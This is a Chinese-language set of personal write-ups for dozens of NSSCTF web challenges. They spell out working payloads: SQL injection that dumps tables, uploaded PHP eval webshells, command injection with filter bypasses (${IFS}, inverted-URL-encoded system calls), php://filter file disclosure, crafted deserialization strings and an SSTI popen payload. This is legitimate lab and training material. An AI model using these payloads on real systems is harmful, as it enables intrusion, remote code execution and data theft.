题目

```
[SWPUCTF 2021 新生赛]gift_F12
https://www.nssctf.cn/problem/382[SWPUCTF 2022 新生赛]ez_ez_php
```

思路f12
![[Pasted image 20261011221239.png]]


题目

```
[SWPUCTF 2021 新生赛]jicao
https://www.nssctf.cn/problem/384
```

cnd  = {a: '1', b: '2'}
print(cnd[a])
// 1

思路
json={"x":"wllm"}
curl -X POST ".../?json={"x":"wllm"}" -d "id=wllmNB" 

![[Pasted image 20261011221313.png]]

get变量名为json, json={"x": "wllm"}，id=wllmNB

但这里要注意win上使用curl记得编码

那么

```
curl -X POST "http://node7.anna.nssctf.cn:27382/?json=%7B%22x%22%3A%20%22wllm%22%7D" -d "id=wllmNB"
```

得到flag.

题目

```
[SWPUCTF 2021 新生赛]easy_md5
https://www.nssctf.cn/problem/386

a[] = 1
b[] = 2
None

/?
?

QNKCDZO
240610708
```

![[Pasted image 20261011221420.png]]

是个弱比较，直接数组绕过

![[Pasted image 20261012071027.png]]


题目

```
[SWPUCTF 2021 新生赛]include
https://www.nssctf.cn/problem/427
```

![[Pasted image 20261012073114.png]]

思路：php伪协议

```
?file=php://filter/convert.base64-encode/resource=flag.php
```


![[Pasted image 20261012073056.png]]

脚本

```python
import base64

s = "PD9waHANCiRmbGFnPSdOU1NDVEZ7NGExMzQ5MjEtYTQyMi00NGI4LTk1ODYtYmQwZjVkMzM3ZTY3fSc7"

print(base64.b64decode(s))
```

得到flag


题目


```
[SWPUCTF 2021 新生赛]easy_sql
https://www.nssctf.cn/problem/387
```

参数是 wllm

![[Pasted image 20261012073556.png]]

wllm=1'，报错

![[Pasted image 20261012073642.png]]

wllm=1“，正常

![[Pasted image 20261012073750.png]]

尝试 1' --+ 或者 1' %23(#的编码)


![[Pasted image 20261012074136.png]]


不报错了，那么我们查询列数。

```
order by 3 %23
```

不报错了，说明只有3列，那么我们就可以查找注入点，使用-1(这里选一个不存在的列数)， 

```
-1' union select 1,2,3 %23
```


![[Pasted image 20261012074614.png]]

2 和 3 可以注入查询语句。database()查询当前数据库名字。

```
-1' union select 1,2,database() %23
```

![[Pasted image 20261012080040.png]]

当前库名字叫test_db，那我们就查询当前库下的表名。

```
-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='test_db' %23
```

![[Pasted image 20261012081948.png]]


知道了表名，一个一个查

```
-1' union select 1,database(),group_concat(column_name) from information_schema.columns where table_name='test_tb' %23
```


![[Pasted image 20261012084212.png]]

直接读取

```
-1' union select 1,database(),group_concat(id,flag) from test_tb %23
```

![[Pasted image 20261012084436.png]]

得到flag


题目
```
[[LitCTF 2023]我Flag呢？ - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3861)
```

f12
![[Pasted image 20261012085301.png]]


题目

```
[[SWPUCTF 2021 新生赛]easyrce - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/424)
```

![[Pasted image 20261012085355.png]]

```
?url=system('ls /');
```

![[Pasted image 20261012085604.png]]

```
?url=system('cat /flllllaaaaaaggggggg');
```

![[Pasted image 20261012085644.png]]

题目

```
[[SWPUCTF 2021 新生赛]caidao - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/383)
```


![[Pasted image 20261012085907.png]]

提示我们使用POST传入参数wllm，那么

![[Pasted image 20261012085946.png]]


题目

```
[[SWPUCTF 2021 新生赛]Do_you_know_http - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/385)
```


![[Pasted image 20261012091013.png]]

browser（浏览器），意思是：请使用WLLM浏览器。用bp直接改user-agent: WLLM

![[Pasted image 20261012092635.png]]

访问a.php

![[Pasted image 20261012092704.png]]

让我们只能在本地访问，那么我们就需要X-Forwarded-For:127.0.0.1，

![[Pasted image 20261012092808.png]]

访问/secretttt.php

![[Pasted image 20261012092856.png]]


题目
```
https://www.nssctf.cn/problem/425
[SWPUCTF 2021 新生赛]babyrce
```


![[Pasted image 20261012093014.png]]

用dp改cookie

![[Pasted image 20261012093207.png]]

得到

![[Pasted image 20261012093221.png]]

禁用了空格，那么我们使用空格绕过
${IFS}
$IFS
代表空格

![[Pasted image 20261012093704.png]]

cat${IFS}/f*

![[Pasted image 20261012093740.png]]


题目

```
[[SWPUCTF 2021 新生赛]ez_unserialize - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/426)
```

dirsearch -u "url"

得到robot.txt

得到cl45s.php

![[Pasted image 20261012113206.png]]


那么我们写个脚本

![[Pasted image 20261012113227.png]]

得到

![[Pasted image 20261012113244.png]]

![[Pasted image 20261012113257.png]]


题目

```
[[LitCTF 2023]导弹迷踪 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3863)
```

ctrl + u, game.js

![[Pasted image 20261012161545.png]]


题目

```
[[LitCTF 2023]PHP是世界上最好的语言！！ - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3865)
```


```php
<? php system("cat /flag"); ?>
```

![[Pasted image 20261012161702.png]]



题目

```
[[SWPUCTF 2021 新生赛]easyupload2.0 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/423)
```

![[Pasted image 20261012164030.png]]

那我们上传一个phtml类型，其中
```php
<?php @eval($_GET['cmd']); phpinfo(); ?>
```

得到地址

![[Pasted image 20261012164203.png]]

访问得到flag

![[Pasted image 20261012164303.png]]


题目

```
[[SWPUCTF 2021 新生赛]easyupload1.0 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/388)
```

打开发现和上一道题都是文件上传，但是这个上传不了php...等类型文件，我们只使用

```php
<?php phpinfo(); ?>
```

然后将类型改为.jpg

![[Pasted image 20261012165553.png]]

最后用bp上传时改为.php

![[Pasted image 20261012165615.png]]

上传后得到目录，打开ctrl+f，得到flag

![[Pasted image 20261012165726.png]]



题目

```
https://www.nssctf.cn/problem/441
[SWPUCTF 2021 新生赛]PseudoProtocols

?wllm=php://filter/read=convert.base64-encode/resource=<文件名>

```

![[Pasted image 20261012170952.png]]

注意到这里有wllm可以使用，那么我们可以用php伪协议直接读取hint.php文件中

```
?wllm=php://filter/convert.base64-encode/resource=hint.php
```

![[Pasted image 20261012171610.png]]

解码一下

![[Pasted image 20261012171623.png]]

访问发现，

![[Pasted image 20261012171633.png]]

要求，a要访问 文件 ，我们使用文件协议，

```
?a=data://text/plain,I want flag
?a=data:text/plain,I want flag

```

得到flag

![[Pasted image 20261012172136.png]]



题目

```
https://www.nssctf.cn/problem/3864
[LitCTF 2023]Follow me and hack me
```

![[Pasted image 20261012173114.png]]

得到提示，那我们直接编写

![[Pasted image 20261012173531.png]]

得到flag



题目
```
https://www.nssctf.cn/problem/429
[SWPUCTF 2021 新生赛]no_wakeup
```

![[Pasted image 20261012173637.png]]


```
__construct，是创建对象时自动调用。 
__wakeup，反序列化时自动调用。 
__destruct，是当对象销毁时自动调用

这里的shal加密，我们不能使得原文和加密后的密文相同，所有我们绕过这个__wakeup.

查阅资料得知，php有一个著名的漏洞，我们需要使用CVE-2016-7124漏洞：
就是当反序列字符串属性个数（成员数）大于真实属性个数时，__wakeu()会被跳过
```

![[Pasted image 20261012175712.png]]

得到

```
O:6:"HaHaHa":2:{s:5:"admin";s:5:"admin";s:6:"passwd";s:4:"wllm";}
```

改为

```
O:6:"HaHaHa":3:{s:5:"admin";s:5:"admin";s:6:"passwd";s:4:"wllm";}
```

得到

![[Pasted image 20261012180110.png]]


题目

```
https://www.nssctf.cn/problem/958
[NCTF 2018]签到题
```

![[Pasted image 20261012180654.png]]

抓包看响应

![[Pasted image 20261012180706.png]]


题目

```
https://www.nssctf.cn/problem/3873
[LitCTF 2023]Ping
```

不能直接在web上，我们使用bp，上来完成。

![[Pasted image 20261012181446.png]]

得到flag

![[Pasted image 20261012181509.png]]


题目

```
https://www.nssctf.cn/problem/2011
[NISACTF 2022]easyssrf
```

使用file协议尝试访问/flag

![[Pasted image 20261012183028.png]]

那我们访问f14g

![[Pasted image 20261012183230.png]]

访问ha1x1ux1u.php

![[Pasted image 20261012183301.png]]

```
stristr(变量, "file") 就是如果参数里面有file字符串在里面，我们就退出，
意思就是不让我们使用file://flag，直接访问flag
```

那么我们使用目录穿越。
```
../../../flag
```


![[Pasted image 20261012184153.png]]



题目

```
[[NSSCTF 2022 Spring Recruit]ezgame - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2074)
```

![[Pasted image 20261012192942.png]]

打开源码，

![[Pasted image 20261012192955.png]]

.js, 搜索over，因为提示说超过 65

![[Pasted image 20261012192921.png]]


题目

```
[[SWPUCTF 2022 新生赛]ez_ez_php - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2640)
```

![[Pasted image 20261012193913.png]]

我们先尝试file=php
![[Pasted image 20261012193941.png]]

想到用 php伪协议在 file 用。但是我们再看一下，能不能直接访问flag.php

![[Pasted image 20261012194057.png]]

那么
```
?file=php://filter/convert.base64-encode/resource=flag.php
```

得到

```
Nice!!!PD9waHANCmVycm9yX3JlcG9ydGluZygwKTsNCmhlYWRlcigiQ29udGVudC1UeXBlOnRleHQvaHRtbDtjaGFyc2V0PXV0Zi04Iik7DQoNCg0KZWNobyAgICJOU1NDVEZ7ZmxhZ19pc19ub3RfaGVyZX0iIC4iPGJyLz4iOw0KZWNobyAicmVhbF9mbGFnX2lzX2luXydmbGFnJyIuIjxici8+IjsNCmVjaG8gIuaNouS4quaAnei3r++8jOivleivlVBIUOS8quWNj+iuruWRoiI7DQo=
```

解码得到flag

![[Pasted image 20261012194212.png]]



题目

```
[[BJDCTF 2020]easy_md5 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/713)
```

![[Pasted image 20261013071350.png]]


发现他要求，我们输入的pass参数的值，并要求，我们的md5编码后结果为真。

```
这里我想到了使用 ffifdyop ，它的 md5 是 'or'6\xc9]\x99\xe9!r,\xf9\xedb\x1c
放到语句中为：select * from 'admin' where password=''or'6\xc9]...'
那么此时： 假 or 真 恒为 真
```

![[Pasted image 20261116155549.png]]

![[Pasted image 20261013071924.png]]


```
?a[]=1&b[]=2
```

![[Pasted image 20261013071954.png]]

```
curl -X POST "http://node4.anna.nssctf.cn:25298/levell14.php" -d "param1[]=0&&param2[]=1"
```

得到flag



题目

```
[[GXYCTF 2019]Ping Ping Ping - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/1096)
```

![[Pasted image 20261013073011.png]]

```
想到了 tac$IFS`ls` 可以查看所有的文件

127.0.0.1;ls
127.0.0.1;tac$IFS`ls`
```

![[Pasted image 20261013073327.png]]



题目

```
[[suctf 2019]EasySQL - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/19)

一个不错的题解
[[SUCTF 2019]EasySQL 1 - Junglezt - 博客园](https://www.cnblogs.com/Junglezt/p/16657688.html)
```

![[Pasted image 20261013074050.png]]

```
没思路，我们直接尝试1, 2, 3
然后尝试 

*, 1
```

![[Pasted image 20261013074150.png]]

得到flag




题目
```
[[LitCTF 2023]1zjs - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3871)
```

![[Pasted image 20261013074932.png]]

ctrl+u

![[Pasted image 20261013074948.png]]

js,

![[Pasted image 20261013075004.png]]

不知道这是什么加密

![[Pasted image 20261013075023.png]]

控制台
```
console.log(密文)
```

![[Pasted image 20261013075133.png]]

得到flag


题目

```
[[SWPUCTF 2021 新生赛]hardrce - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/439)
```

![[Pasted image 20261013084800.png]]

这里我们需要对使用取反url编码，先对字符传进行取反后url编码，使用system('ls /')等命令完成

![[Pasted image 20261013084904.png]]

注意这里的使用时需要加(~...); 别忘了 ';'

```

?wllm=(~%8C%86%8C%8B%9A%92)(~%93%8C%DF%D0);
(~%8C%86%8C%8B%9A%92) -> system
(~%93%8C%DF%D0) -> ls /
记得加 ;

?wllm=(~%8C%86%8C%8B%9A%92)(~%9C%9E%8B%DF%D0%99%93%93%93%93%93%9E%9E%9E%9E%9E%9E%98%98%98%98%98%98%98);

```

![[Pasted image 20261013085115.png]]

![[Pasted image 20261013085123.png]]



题目
```
https://www.nssctf.cn/problem/3867/
[LitCTF 2023]作业管理系统 
```

admin; admin

![[Pasted image 20261013090308.png]]

上传

```php
<?php eval($_GET["cmd"]); ?>
```

![[Pasted image 20261013090939.png]]

![[Pasted image 20261013090946.png]]




题目

```
[[SWPUCTF 2021 新生赛]error - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/428)
```

![[Pasted image 20261013173107.png]]

sql注入，还是sql报错注入

![[Pasted image 20261013173133.png]]

```
1' order by 3 %23 不报错
1' order by 4 %23 报错
说明只有3列
```

![[Pasted image 20261013173231.png]]

我们这里使用
```
-1' union select 1,extractvalue(1,concat(0x7e,(select database()))),3 %23
```

得到 当前库名

![[Pasted image 20261013173810.png]]

```
接下来就是再将database()替换为常规的注入语句

-1' union select 1,extractvalue(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()))),3 %23
```

![[Pasted image 20261013174545.png]]

得到两个表名

```
-1' union select 1,extractvalue(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='test_tb'))),3 %23
```

![[Pasted image 20261013174807.png]]

读取flag

```
-1' union select 1,extractvalue(1,concat(0x7e,(select group_concat(id,'~',flag) from test_tb))) %23
```

![[Pasted image 20261013175640.png]]

但是发现flag太长使用

```
-1' union select 1,extractvalue(1,concat(0x7e,(select substring(group_concat(id,'~',flag),25,30) from test_tb))),3 %23
```

![[Pasted image 20261013175631.png]]



题目

```
[[ZJCTF 2019]NiZhuanSiWei - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/22)
```

![[Pasted image 20261013185025.png]]

```
?text=data://text/plain,welcome to the zjctf
```

![[Pasted image 20261013185623.png]]

```
不让再 file 里面写 flag自动 最后反序列化 password, 那么我们就用php伪协议再file读取useless.php

file=php://filter/convert.base64-encode/resource=useless.php
```

得到base64编码，解码时别忘了检查并添加'='

![[Pasted image 20261013193128.png]]

```
__tostring 当参数被当作字符串使用是调用，那我们直接用serialize(变量)设置为字符串格式。
```

![[Pasted image 20261013193545.png]]

```
那么我们写个php
```

![[Pasted image 20261013195545.png]]

得到

```
O%3A4%3A%22Flag%22%3A1%3A%7Bs%3A4%3A%22file%22%3Bs%3A8%3A%22flag.php%22%3B%7D

构造
?text=data://text/plain,welcome to the zjctf&file=useless.php&password=O%3A4%3A"Flag"%3A1%3A%7Bs%3A4%3A"file"%3Bs%3A8%3A"flag.php"%3B%7D

这里不要忘了将file设为useless.php，将其加载进代码中
```

![[Pasted image 20261013195814.png]]


题目

```
[[鹏城杯 2022]简单包含 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2422)
```

![[Pasted image 20261013201710.png]]

```
尝试直接访问，访问不到
```

![[Pasted image 20261013201720.png]]

尝试php伪协议也不行

![[Pasted image 20261013201755.png]]

那我们查看index.php呢？

![[Pasted image 20261013201827.png]]

解码

![[Pasted image 20261013201914.png]]

得到

![[Pasted image 20261013201923.png]]

要求输入要大于800，要求不能包含flag。

```
curl -X POST "http://node4.anna.nssctf.cn:24170/" -d "a=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa&flag=php://filter/convert.base64-encode/resource=/var/www/html/flag.php"

PD9waHAgPSdOU1NDVEZ7YjI3MTBlY2YtYWMyNy00MTBkLTkwYTYtZTE5YTE1Njc1Y2E4fSc7Cg==
<code><span style="color: #000000">
<span style="color: #0000BB">&lt;?php&nbsp;<br />highlight_file</span><span style="color: #007700">(</span><span style="color: #0000BB">__FILE__</span><span style="color: #007700">);<br />include(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">"flag"</span><span style="color: #007700">]);<br /></span><span style="color: #FF8000">//flag&nbsp;in&nbsp;/var/www/html/flag.php;</span>
</span>
</code><br />
```

解码得到flag

![[Pasted image 20261013202414.png]]



题目

```
[[SWPUCTF 2021 新生赛]pop - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/440)
```

![[Pasted image 20261013202533.png]]

```
写脚本
```

![[Pasted image 20261014081222.png]]

得到

```
O%3A4%3A%22w22m%22%3A1%3A%7Bs%3A4%3A%22w00m%22%3BO%3A4%3A%22w33m%22%3A2%3A%7Bs%3A4%3A%22w00m%22%3BO%3A4%3A%22w44m%22%3A2%3A%7Bs%3A11%3A%22%00w44m%00admin%22%3Bs%3A4%3A%22w44m%22%3Bs%3A9%3A%22%00%2A%00passwd%22%3Bs%3A5%3A%2208067%22%3B%7Ds%3A4%3A%22w22m%22%3Bs%3A7%3A%22Getflag%22%3B%7D%7D
```

![[Pasted image 20261014082108.png]]



题目

```
[[SWPUCTF 2021 新生赛]finalrce - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/438)
```

![[Pasted image 20261014082541.png]]

```
exec()将参数中的命令当做系统命令执行

l's' / |tee 1.txt
写入到 1.txt 中
```

![[Pasted image 20261014082526.png]]

```
?url=tac /flllll\aaaaaaggggggg |tee 2.txt
```

![[Pasted image 20261014082935.png]]



题目

```
[[UUCTF 2022 新生赛]websign - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3053)
```

![[Pasted image 20261014083032.png]]

```
禁用了 ctrl+u 和 f12，
我们使用 前缀，这里我想到随便打开一个网页然后ctrl+u，复制他的前后缀就行，不用背
```



题目

```
[[HDCTF 2023]Welcome To HDCTF 2023 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3786)
```

![[Pasted image 20261014083409.png]]

什么都没有，那我们查看js源码

![[Pasted image 20261014083436.png]]

找到gameover函数，还有flag密文

```
console.log(密文)得到flag
```





题目

```
[[HNCTF 2022 Week1]Interesting_include - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2900)
```

![[Pasted image 20261014083640.png]]

用php伪协议得到flag

![[Pasted image 20261014084407.png]]

![[Pasted image 20261014084527.png]]



题目

```
[[NSSCTF 2022 Spring Recruit]babyphp - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2076)
```

![[Pasted image 20261014084609.png]]

我们逐个尝试

```
C:\Users\GQFth>curl -X POST "http://node4.anna.nssctf.cn:25245/" -d "a[]=1&b1[]=1&b2[]=2&c1='0e12345'&c2='0e67890'"
```

回显

```
yee

因为md5验证没有通过，我们使用字符串
240610708
QNKCDZO

```

尝试

```
curl -X POST "http://node4.anna.nssctf.cn:25245/" -d "a[]=1&b1[]=1&b2[]=2&c1=240610708&c2=QNKCDZO"
```

得到flag



题目

```
[[SWPUCTF 2022 新生赛]ez_ez_php(revenge) - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2821)
```

![[Pasted image 20261014090150.png]]

php伪协议

```
得到的flag不对，我们需要使用?file=php://filter/reosurce=/flag
得到flag
```


题目

```
[[UUCTF 2022 新生赛]ez_rce - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3090)
```

![[Pasted image 20261014090950.png]]

```
我们注意到非常多的命令被禁用了
我们可以使用printf(`命令`)
这里加``是将命令做为系统命令执行，等同于shall_exec()。
```

![[Pasted image 20261014091537.png]]

得到flag


题目

```
[[鹤城杯 2021]EasyP - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/463)
```

![[Pasted image 20261014091637.png]]

```
$_SERVER['PHP_SELF'] /index.php/foo
$_SERVER['REQUEST_URI'] /index.php?show_source=1

要求完整路径 /index.php
其中第一个结尾要求必须为utils.php
还要求有show_source

构造payload:
/index.php/utils.php/%ff?%73how_source=1

这里的%ff = \xff 因为最后的判断 需要, basename取最后一段/进行检查，而程序会得到\xff，不合法，退回到上一级，得到utils.php，这是我们想要的。

```

![[Pasted image 20261014095043.png]]



题目

```
[[HUBUCTF 2022 新生赛]checkin - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2602)
```

![[Pasted image 20261014095156.png]]

```
我们发现可以传入info，那我们是不是可以传入一个数组，其中包含了需要判断的参数，然后将参数覆盖掉，我们是不是就可以得到flag，
注意这里发现是弱比较==，那我们是不是可以直接传入true.
```

![[Pasted image 20261014100159.png]]

![[Pasted image 20261014100148.png]]


题目

```
[[HNCTF 2022 Week1]2048 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2898)
```

方法一：
![[Pasted image 20261014101252.png]]

方法二：
![[Pasted image 20261014101310.png]]



题目

```
[[GDOUCTF 2023]EZ WEB - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3740)
```

![[42e6e60a-bf63-4488-af9e-49c69be75c92.png]]

他说就在周围某处

![[Pasted image 20261014114649.png]]

/src

![[Pasted image 20261014114705.png]]

他说要用PUt放方法访问，dp转包更改。

![[Pasted image 20261014114748.png]]



题目

```
[[HNCTF 2022 Week1]easy_html - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2899/)
```

![[Pasted image 20261014121557.png]]

访问f14g.php
手机号11位但是maxlength=10，改为11，重新输入即可。

![[Pasted image 20261014121756.png]]


题目

```
[[SWPUCTF 2022 新生赛]1z_unserialize - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2883)
```

![[Pasted image 20261014121842.png]]


```
这里发现反序列化后调用a = this->lt，并使用$a($this->lly), 并且没有任何检查
那么我们可以使用system('ls /'), lt='system', lly='ls /'
```

![[Pasted image 20261014123451.png]]


![[Pasted image 20261014123503.png]]


![[Pasted image 20261014123513.png]]

![[Pasted image 20261014123521.png]]

题目链接

```
[[SWPUCTF 2022 新生赛]奇妙的MD5 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2638)
```

![[Pasted image 20261014124707.png]]

字符“ffifdyop”

![[Pasted image 20261014124747.png]]

```
?x[]=1&y[]=2
```

![[Pasted image 20261014124812.png]]

![[Pasted image 20261014124819.png]]


题目

```
[[CISCN 2019华东南]Web11 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/5)
```

![[QQ_1791956987620.png]]

注意到右上角显示ip，我们是不是可以使用
```
X-Forwarded-For:{4*4}
```
来查看是不是SSTI
![[Pasted image 20261014135124.png]]
那么
![[Pasted image 20261014135146.png]]

![[Pasted image 20261014135156.png]]



题目

```
http://node5.anna.nssctf.cn:25679/
# [GDOUCTF 2023]hate eat snake
```


![[Pasted image 20261014140325.png]]

在js找到sorce
![[Pasted image 20261014140501.png]]

控制台输入

```
this['getScore'] = 64
```

得到flag

![[Pasted image 20261014142128.png]]


题目

```
[[SWPUCTF 2022 新生赛]ez_ez_unserialize - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3082)
```

![[Pasted image 20261014142212.png]]


```
这里的request是将get, post, put 合并在一起，都可以得到flag
但是这里有wakeup，需要将属性改为>本身属性的值.

```

![[Pasted image 20261014143635.png]]

```
O:1:"X":1:{s:1:"x";s:13:"fllllllag.php";}

O%3A1%3A%22X%22%3A2%3A%7Bs%3A1%3A%22x%22%3Bs%3A13%3A%22fllllllag.php%22%3B%7D
```

![[Pasted image 20261014143651.png]]


题目

```
[[MoeCTF 2022]baby_file - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3345)
```

```
?file=php://filter/convert.base64-encode/resource=flag.php
```

![[Pasted image 20261014144850.png]]


题目

```
[[羊城杯 2020]easycon - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/1421)
```

![[Pasted image 20261014150631.png]]

![[Pasted image 20261014150640.png]]

![[Pasted image 20261014150647.png]]

![[Pasted image 20261014150715.png]]

![[Pasted image 20261014150723.png]]

我们需要写一个html, 将base64密文转为图片。

```html
<html>

    <body>

        <head>

            <title>index.html</title>

        </head>

    </body>
    <img src="data:image/jpeg;base64,密文"
</html>
```

![[Pasted image 20261014151029.png]]




题目

```
[[GKCTF 2020]cve版签到 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/1300)
```

```
这个不会
?url=http://127.0.0.123%00www.ctfhub.com
```






题目

```
[[NISACTF 2022]checkin - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2035)
```

![[Pasted image 20261014153530.png]]


```
直接提交发现不行，都知道vscode有不可见字符
```

![[Pasted image 20261014160052.png]]
payload
![[Pasted image 20261014160156.png]]

![[Pasted image 20261014160220.png]]

```
?ahahahaha=jitanglailo&%E2%80%AE%E2%81%A6Ugeiwo%E2%81%A9%E2%81%A6cuishiyuan=%E2%80%AE%E2%81%A6+Flag%21%E2%81%A9%E2%81%A6N1SACTF
```

得到flag

![[Pasted image 20261014160247.png]]



题目

```
[[HCTF 2018]Warmup - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/162)
```

![[Pasted image 20261014162836.png]]

![[Pasted image 20261014162858.png]]

![[Pasted image 20261014162906.png]]

```
尝试file=hint.php
```

![[Pasted image 20261014163001.png]]

```
因为函数会截取? , 我们加一个?
?file=hint.php?/../../../../ffffllllaaaagggg
```

![[Pasted image 20261014163041.png]]

得到flag



题目

```
[[HNCTF 2022 Week1]Interesting_http - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2897)
```

![[Pasted image 20261014165304.png]]

那我们尝试
```
curl -X POST "http://node4.anna.nssctf.cn:21141/" -d "want=flag"
```
得到
```
<h1>Not admin!</h1>
```
那我们
```
curl -X POST "http://node4.anna.nssctf.cn:21141/" -d "want=flag" -b "user=admin"

Not location

curl -X POST "http://node4.anna.nssctf.cn:21141/" -d "want=flag" -b "user=admin" -H "X-Forwarded-For:127.0.0.1"

NSSCTF{51ac92d3-364c-4c38-be57-7539edd93913}
```


题目

```
https://www.nssctf.cn/problem/2025
[NISACTF 2022]babyupload
```

![[Pasted image 20261014172441.png]]

![[Pasted image 20261014172450.png]]

随便上传了一个文件发现不行。
![[Pasted image 20261014172548.png]]

访问目录，得到网站逻辑脚本

![[Pasted image 20261014172754.png]]

```
没思路，我们参考题解知道了可以使用特性，bp抓包将文件名改为/flag，
因为如果是/开通在os.path.join()拼接时会变成绝对路径。
```

![[Pasted image 20261014172953.png]]

得到目录访问，得到flag

![[Pasted image 20261014173020.png]]



题目

```
[[GDOUCTF 2023]受不了一点 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3727)
```

![[Pasted image 20261014173136.png]]


```
curl -X POST "http://node4.anna.nssctf.cn:24960/?aaa=114514a&bbb=114514b&flag=1" -d "ctf[]=1&gdou[]=2&flag=1&key=system" -b "cookie=j0k3r"

cancanwordflag

这里我们要注意aaa 可以使用 114514a 可以我们就可以完美的完成这个判断

最后的 flag只要有一个就行
```



题目

```
[[HNCTF 2022 Week1]What is Web - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2896)
```

![[Pasted image 20261014180645.png]]

抓包重定向发送，知道，解码

![[Pasted image 20261014181649.png]]


题目

```
https://www.nssctf.cn/problem/1852
[NISACTF 2022]babyserialize

这个不会
```

![[Pasted image 20261014191316.png]]

![[Pasted image 20261014191339.png]]


题目

```

```

![[Pasted image 20261014192113.png]]

让我们从本地地址访问

```
那就用，
X-Forwarded-For:127.0.0.1
```

![[Pasted image 20261014192139.png]]

跳到家的章节
```
Referer=127.0.0.1
```

![[Pasted image 20261014192211.png]]

得到flag



题目
```
[[HNCTF 2022 WEEK2]ez_SSTI - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2953)
```

```
假设我们得到了name参数名
{{7*7}}

得到49

{{config.__class__.__init__.__globals__['os'].popen('cat flag').read()}}
```

![[Pasted image 20261014194411.png]]



题目
```
[[MoeCTF 2021]babyRCE - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/3409)
```

![[Pasted image 20261014195230.png]]

```
?rce=c\at${IFS}???.php
```

![[Pasted image 20261014201155.png]]



题目

```
[[NISACTF 2022]popchains - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/2099)
```

```
又是难忘的记忆，不知道下次做这个题是什么时候，相关思路保存在题解目录下的php中
```

![[Pasted image 20261015135131.png]]

![[Pasted image 20261015135152.png]]

解码得到flag



题目

```
[[WUSTCTF 2020]朴实无华 - CTF 题目 - NSSCTF](https://www.nssctf.cn/problem/1988)
```

```
./robots.txt
```

![[Pasted image 20261015140947.png]]

```
/fAke_f1agggg.php
```

![[Pasted image 20261015141001.png]]

![[Pasted image 20261015141041.png]]

![[Pasted image 20261015141642.png]]

```
?num=1e4&md5=0e215962017&get_flag=ls$IFS

解释：
	1e4, 在这里1e4+1得到1e5
	0e215962017 md5加密后还是 0e215962017
	最后的判断 会检查空格 会替代 cat 为 wctf2020
```

![[Pasted image 20261015143329.png]]

```
